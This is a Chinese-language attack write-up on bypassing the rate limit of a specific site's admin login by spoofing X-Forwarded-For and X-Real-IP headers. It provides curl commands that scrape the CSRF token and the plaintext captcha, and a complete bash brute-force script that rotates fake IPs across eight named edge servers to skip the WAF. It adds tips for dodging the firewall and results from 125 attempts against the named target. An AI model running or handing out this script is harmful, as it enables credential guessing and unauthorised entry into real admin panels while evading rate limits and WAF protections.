# 后台登录限速可被 X-Forwarded-For 伪造完全绕过

## 原理 / 前提

`/admin/login.php`（POST 表单 `csrf/username/password/captcha`）做了应用层「同一客户端 IP 15 分钟内约 4~5 次」的限制，但限速键取自客户端可任意伪造的 `X-Forwarded-For` / `X-Real-IP`，不是 TCP 源 IP。每次换一个随机 XFF 即可在同一台机器、同一个出口上无限次提交口令。

前提：
1. 入口未前置会拦截弱口令的 WAF（否则先 403/1126；用 `--resolve` 打到不走 WAF 的同 vhost 节点，或带浏览器 UA）；
2. 登录页 GET 一次可取 `name="csrf"` 隐藏值与明文 4 位验证码（验证码直接写在 `#captchaBtn` 文本里，不是图片）；
3. 能改写请求头——不需要任何代理池。

## 判定流程（先对照，再放量）

### 0) 基线：确认能取 csrf 与明文验证码

```bash
IP=64.118.147.24; H=b472x.com; J=$(mktemp)
curl -sk -m 12 --resolve $H:443:$IP -A "$UA" -c "$J" "https://$H/admin/login.php" -o page.html -w 'GET %{http_code} %{size_download}\n'
grep -oP 'name="csrf" value="\K[^"]+' page.html | head -1
grep -oP 'captchaBtn[^>]*>\K[0-9]{4}' page.html | head -1
```

预期 `GET 200 2606` + 32 位 csrf + 4 位数字验证码。

### 1) 对照组：固定 XFF 连发 6 次，第 6 次应被限速

```bash
IP=64.118.147.9; H=b472x.com
for i in 1 2 3 4 5 6; do
  J=$(mktemp)
  P=$(curl -sk -m 12 --resolve $H:443:$IP -A "$UA" -c "$J" "https://$H/admin/login.php")
  CS=$(echo "$P"|grep -oP 'name="csrf" value="\K[^"]+')
  CP=$(echo "$P"|grep -oP 'captchaBtn[^>]*>\K[0-9]{4}')
  R=$(curl -sk -m 12 --resolve $H:443:$IP -A "$UA" -b "$J" -c "$J" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        -H 'X-Forwarded-For: 10.7.7.7' -H 'X-Real-IP: 10.7.7.7' \
        --data-binary "csrf=$CS&username=admin&password=zzq9x7&captcha=$CP" \
        -o f$i.html -w '%{http_code} %{size_download}' "https://$H/admin/login.php")
  echo "#$i $R $(grep -oE '账号或密码错误|验证码错误|尝试次数过多' f$i.html|head -1)"
  rm -f "$J"; sleep 0.5
done
```

预期：#1~#5 → `200 2740 账号或密码错误`；#6 → `200 2762 尝试次数过多`。

### 2) 绕过验证：每次换随机 XFF，连发 8 次

同一节点、同链路，仅把 `X-Forwarded-For` / `X-Real-IP` 依次换成 `10.9.9.1`…`10.9.9.8`。预期 8/8 全部 `200 2740`，零 2762。

### 3) 放量：随机 XFF + 随机节点 + 独立 jar

```bash
#!/bin/bash
# XFF-rotating weak-password replay against no-WAF vhost nodes.
# Rate-limit key proven = client IP taken from X-Forwarded-For (same XFF -> 6th attempt 200/2762).
# So each attempt uses a fresh random XFF/X-Real-IP, fresh cookie jar, GET then immediate POST.
H=b472x.com
EDGES=(64.118.147.24 64.118.147.9 64.118.144.18 64.118.147.17 64.118.144.183 64.118.147.80 64.118.147.134 64.118.147.79)
CREDS="$1"
mkdir -p hits
: > runlog.csv
n=0; ei=0; hit=0
while IFS= read -r line; do
  line="${line%%$'\r'}"; case "$line" in ''|'#'*) continue;; esac
  U="${line%%:*}"; P="${line#*:}"; n=$((n+1))
  IP="${EDGES[$((ei % ${#EDGES[@]}))]}"; ei=$((ei+1))
  XFF="$((RANDOM%223+1)).$((RANDOM%256)).$((RANDOM%256)).$((RANDOM%254+1))"
  J=$(mktemp); OUT="hits/_tmp.${n}.html"
  G=$(curl -sk -m 12 --resolve $H:443:$IP -A "$ARTEX_UA" -H "X-Forwarded-For: $XFF" -H "X-Real-IP: $XFF" -c "$J" "https://$H/admin/login.php")
  CS=$(echo "$G"|grep -oP 'name="csrf" value="\K[^"]+'); CP=$(echo "$G"|grep -oP 'captchaBtn[^>]*>\K[0-9]{4}')
  if [ -z "$CS" ] || [ -z "$CP" ]; then echo "$n,$U,$P,$IP,$XFF,GETFAIL" >> runlog.csv; rm -f "$J" "$OUT"; continue; fi
  R=$(curl -sk -m 12 --resolve $H:443:$IP -A "$ARTEX_UA" -H "X-Forwarded-For: $XFF" -H "X-Real-IP: $XFF" \
      -b "$J" -c "$J" -H 'Content-Type: application/x-www-form-urlencoded' \
      --data-binary "csrf=$CS&username=$U&password=$P&captcha=$CP" -o "$OUT" -w '%{http_code} %{size_download}' "https://$H/admin/login.php")
  MSG=$(grep -oE '账号或密码错误|验证码错误|尝试次数过多|会话失效|网站防火墙' "$OUT" 2>/dev/null|head -1)
  FORM=$(grep -c 'name="username"' "$OUT" 2>/dev/null)
  case "$R" in
    302*) HIT=1;;
    *) if [ "$(echo "$R"|cut -d' ' -f1)" = "200" ] && [ "$FORM" = "0" ] && [ -z "$MSG" ]; then HIT=1; else HIT=0; fi;;
  esac
  if [ "$HIT" = "1" ]; then
    hit=$((hit+1)); cp "$OUT" "hits/${U}__${P}.html"; cp "$J" "hits/${U}__${P}.jar"
    echo "$n,$U,$P,$IP,$XFF,HIT,$R,$MSG" | tee -a runlog.csv; echo ">>> HIT $U:$P @ $IP (xff=$XFF) resp=$R"
  else
    echo "$n,$U,$P,$IP,$XFF,FAIL,$R,$MSG" >> runlog.csv
  fi
  rm -f "$J" "$OUT"
  sleep 0.2
done < "$CREDS"
echo "done n=$n hits=$hit"
```

用法：`bash brute_xff.sh creds.txt`（每行 `user:pass`，`#` 开头为注释）。`ARTEX_UA` 换成浏览器 UA。

## 判据

| 响应 | 含义 |
|---|---|
| 200 / 2740B「账号或密码错误」 | 已过验证码、到达 PHP 校验，可继续 |
| 200 / 2762B「尝试次数过多」 | 该 XFF 计数耗尽，换 XFF 继续，不算失败 |
| 200 / 2734B「验证码错误」 | GET→POST 过慢或验证码取错，重取一次 |
| 302 / 回包不含 `name="username"` 且下发登录 cookie | 口令命中 |

批量跑完要核对：若出现大量 2762 说明 XFF 没真正变化；若大量 2734 说明会话/验证码绑定被打破（每个请求都要独立 jar，且 GET 与 POST 必须同一 jar、同一 XFF）。

## 常见失败原因

- **403 / 1126「网站防火墙」**：该节点前置了 WAF，被按弱口令拦，不是限速；`--resolve` 换到无 WAF 节点，或补浏览器 UA。
- **XFF 不生效**：应用可能取 `remote_addr`，或前置代理把 XFF 追加成一串（此时伪造值必须在最前）。先做第 1 步对照，出现 2762 才说明键可伪造。
- **2734 验证码错误**：GET 到 POST 间隔过长（保持 2 秒内）、复用了别的请求的 jar/验证码。
- **限速与 WAF 是两层**：绕过应用层限速不等于绕过 WAF，弱口令特征仍可能被 WAF 命中。

## 实测结果（供参考）

- 对照：固定 XFF，6 次内第 6 次即 2762（f1..f6.html）。
- 绕过：换 XFF 后同节点 8/8 全 2740，零 2762（r1..r8.html）。
- 放量：8 节点轮换 XFF 跑 125 条，125/125 全 200/2740，零 2762、零 2734；单节点 1 分钟内 11 次未被锁。口令命中 0（说明口令强度尚可，但限速面已移除）。